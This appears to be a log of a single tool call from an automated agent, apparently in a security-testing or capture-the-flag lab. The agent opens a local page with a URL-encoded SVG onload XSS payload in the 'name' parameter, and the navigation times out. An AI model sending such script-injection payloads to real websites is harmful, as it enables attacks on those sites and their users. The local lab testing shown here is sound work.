# Tool Call Report: use_browser

## Basic Info

- **Tool**: use_browser
- **Task**: 1-6
- **Identifier**: browser_svg_alert_with_dialog_
- **Call ID**: 3Kl6HohmOYmPyWwLbK8xR2dW17d

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headless: "yes"
op: open
session: ai-browser
timeout: 30
url: http://127.0.0.1:32831/page?name=%3Csvg%20onload%3Dalert(%27XSS%27)%3E
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] browser opened, session=ai-browser, headless=true
[error] failed to navigate to http://127.0.0.1:32831/page?name=%3Csvg%20onload%3Dalert(%27XSS%27)%3E: wait page load: context deadline exceeded
``````````

## STDERR

(empty)
